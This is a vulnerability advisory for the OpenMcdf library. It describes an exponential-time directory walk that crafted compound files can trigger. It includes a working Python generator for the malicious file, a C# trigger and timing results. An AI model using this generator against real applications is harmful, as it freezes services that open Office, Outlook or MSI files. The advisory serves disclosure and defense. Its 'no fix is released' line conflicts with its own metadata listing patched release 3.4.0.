---
title: EnumerateEntries takes exponential time on a crafted directory tree with shared subtrees
summary: A compound file of a few kilobytes can make OpenMcdf's EnumerateEntries walk the same entries billions of times, so listing an untrusted Office file or .msg hangs the thread.
ghsa: GHSA-m5mp-6m6f-wpp6
repo: openmcdf/openmcdf
severity: medium
cwes: [CWE-834]
ecosystem: nuget
packages:
  - { name: OpenMcdf, affected: '>= 3.1.4', patched: 3.4.0 }
fixes:
  - https://github.com/openmcdf/openmcdf/pull/500
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: jeremy-visionaid, role: coordinator }
  - { login: jeremy-visionaid, role: remediation_developer }
timeline:
  - { date: 2026-09-23, event: reported }
  - { date: 2026-09-28, event: triaged }
  - { date: 2026-10-02, event: patched }
  - { date: 2026-10-26, event: released, note: 3.4.0 }
  - { date: 2026-10-26, event: published }
links:
  - { label: 3.4.0 release notes, url: 'https://github.com/openmcdf/openmcdf/releases/tag/v3.4.0' }
---

## Summary

OpenMcdf reads a Compound File's directory entries as a red-black tree linked by `LeftSiblingId` and `RightSiblingId`. `DirectoryTreeEnumerator`, behind the public `Storage.EnumerateEntries()` / `RootStorage.EnumerateEntries()`, walks that tree in order. Its only guards are an ordering check between each node and its immediate parent, and a check that each node pushed onto the traversal stack sorts before the current stack top. Neither guard records which entries have already been visited.

Because the sibling links come straight from the file, two different parents can point at the same child entry. That child's whole subtree is then walked once under each parent. Nesting this doubles the work at every level, so a directory of N entries drives close to 2^(N/3) entry reads. Each read fetches a fresh 128-byte directory entry from the stream, so the cost is real I/O. A caller that opens an untrusted file and lists it - the first thing almost every consumer does - hangs on that thread with no exception to catch.

3.1.3 rejected these files with "Directory tree contains a loop" (Brent's cycle detection). 3.1.4 swapped that for the local ordering checks and stopped catching them, so 3.1.4 through the current 3.3.0 are affected.

## Proof of concept

The smallest case needs three entries, ordered `A < B < C`, with B as the child root:

```
B.Left = A   B.Right = C   C.Left = A
```

The walk yields `A, B, A, C` - A twice, from three entries. Wrapping any structure S in two new higher-sorting entries D and E (`D.Left = S`, `D.Right = E`, `E.Left = S`) makes the walk `S, D, S, E`, doubling S. Stacking that `depth` times is exponential. This generator emits a valid CFB doing exactly that; every sibling link passes the format checks.

```python
import struct, sys
EOC=0xFFFFFFFE; FREE=0xFFFFFFFF; NS=0xFFFFFFFF

def entry(name, typ, left, right, child, start):
    b = bytearray(128)
    nb = name.encode('utf-16-le'); b[:len(nb)] = nb
    struct.pack_into('<H', b, 64, len(nb) + 2)          # name length incl. null
    b[66] = typ; b[67] = 1                               # type; colour (unchecked)
    struct.pack_into('<III', b, 68, left, right, child)
    struct.pack_into('<I', b, 116, start)
    return bytes(b)

def build(depth):                                        # A < subtree < P < C per level
    nodes = []; order = []
    def new(): nodes.append({'l': NS, 'r': NS}); return len(nodes) - 1
    def g(i):
        if i == 0:
            n = new(); order.append(n); return n
        a, c, p = new(), new(), new()
        order.append(a); sub = g(i - 1); order.append(p); order.append(c)
        nodes[p]['l'] = a; nodes[p]['r'] = c
        nodes[a]['r'] = sub; nodes[c]['l'] = sub          # A.right and C.left share subtree
        return p
    rc = g(depth)
    return nodes, {n: i for i, n in enumerate(order)}, rc

def emit(depth, path):
    nodes, rank, rc = build(depth)
    des = [entry("Root Entry", 5, NS, NS, rc + 1, EOC)]   # index 0 = root
    for i, n in enumerate(nodes):
        L = NS if n['l'] == NS else n['l'] + 1
        R = NS if n['r'] == NS else n['r'] + 1
        des.append(entry(f"{rank[i]:08d}", 1, L, R, NS, 0))
    K = (len(des) + 3) // 4                                # 4 entries per 512-byte sector
    while len(des) < K * 4: des.append(bytes(128))
    fat = [FREE] * 128; fat[0] = 0xFFFFFFFD                # sector 0 = FAT
    for s in range(1, K + 1): fat[s] = s + 1 if s < K else EOC
    h = bytearray(512)
    h[:8] = bytes([0xD0,0xCF,0x11,0xE0,0xA1,0xB1,0x1A,0xE1])
    struct.pack_into('<HHHHH', h, 24, 0x3E, 3, 0xFFFE, 9, 6)
    struct.pack_into('<I', h, 44, 1)                       # FAT sector count
    struct.pack_into('<I', h, 48, 1)                       # first directory sector
    struct.pack_into('<I', h, 56, 4096)                    # mini-stream cutoff
    struct.pack_into('<II', h, 60, EOC, 0); struct.pack_into('<II', h, 68, EOC, 0)
    difat = [FREE] * 109; difat[0] = 0
    for i, x in enumerate(difat): struct.pack_into('<I', h, 76 + i * 4, x)
    with open(path, 'wb') as f:
        f.write(h); f.write(b''.join(struct.pack('<I', x) for x in fat)); f.write(b''.join(des))

emit(int(sys.argv[1]), sys.argv[2])                        # e.g. python gen.py 24 crafted.cfb
```

Consumer, on a clean `dotnet add package OpenMcdf --version 3.3.0`:

```csharp
using var root = RootStorage.Open(File.OpenRead("crafted.cfb"));
foreach (var e in root.EnumerateEntries())
    ;
```

Measured against the published 3.3.0 package:

```
depth 16   7.7 KB   50 entries       262,141 yielded   0.4 s
depth 20   9.2 KB   62 entries     4,194,301 yielded   3.4 s
depth 24  10.7 KB   74 entries    67,108,861 yielded    55 s
depth 30  12.8 KB   92 entries   ~4.3 billion       still running after 20 s
```

The yield count is 2^(depth+2) - 3 for 3*depth+2 entries.

## Impact

Any application that enumerates an untrusted compound file - legacy Office documents, Outlook `.msg`, MSI, `Thumbs.db`, and the parsers built on OpenMcdf - can be frozen by a file of a few kilobytes. No fix is released; 3.1.3 and earlier are not affected.
